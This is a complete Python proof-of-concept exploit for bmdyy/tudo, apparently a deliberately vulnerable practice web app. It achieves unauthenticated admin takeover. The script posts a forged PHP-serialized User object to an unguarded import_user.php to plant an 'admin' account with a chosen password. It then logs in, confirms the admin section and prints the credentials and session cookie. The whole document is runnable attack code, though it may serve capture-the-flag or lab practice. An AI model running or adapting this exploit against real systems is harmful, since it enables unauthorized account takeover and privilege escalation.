#!/usr/bin/env python3
"""Unauth -> admin on bmdyy/tudo: inject an 'admin' row via the unguarded
import_user.php, then log in. Usage: python3 poc_unintended.py [target_url]"""

import hashlib
import secrets
import string
import sys

import requests


def serialize_user(username, password_hash, description):
    """PHP serialize() of a TUDO `User` object (byte-length strings)."""
    def s(v):
        return f's:{len(v.encode())}:"{v}";'
    body = s("username") + s(username) + s("password") + s(password_hash) \
        + s("description") + s(description)
    return f'O:4:"User":3:{{{body}}}'


def main():
    target = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8000").rstrip("/")
    password = "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(20))
    pw_hash = hashlib.sha256(password.encode()).hexdigest()

    s = requests.Session()
    s.verify = False

    # 1. inject an admin row (no auth needed on import_user.php)
    payload = serialize_user("admin", pw_hash, "pwned")
    r = s.post(f"{target}/admin/import_user.php", data={"userobj": payload}, allow_redirects=False)
    if r.status_code not in (200, 302):
        sys.exit(f"[-] import_user.php returned {r.status_code}")
    print(f"[+] injected admin / {password}")

    # 2. log in as the admin we just created
    r = s.post(f"{target}/login.php", data={"username": "admin", "password": password},
               allow_redirects=False)
    if not (r.status_code == 302 and r.headers.get("Location", "").endswith("/index.php")):
        sys.exit("[-] login failed")

    # 3. confirm admin
    if "[Admin Section]" in s.get(f"{target}/index.php").text:
        print(f"[+] admin confirmed -> admin / {password} (PHPSESSID={s.cookies.get('PHPSESSID')})")
    else:
        sys.exit("[-] logged in but not admin")


if __name__ == "__main__":
    main()
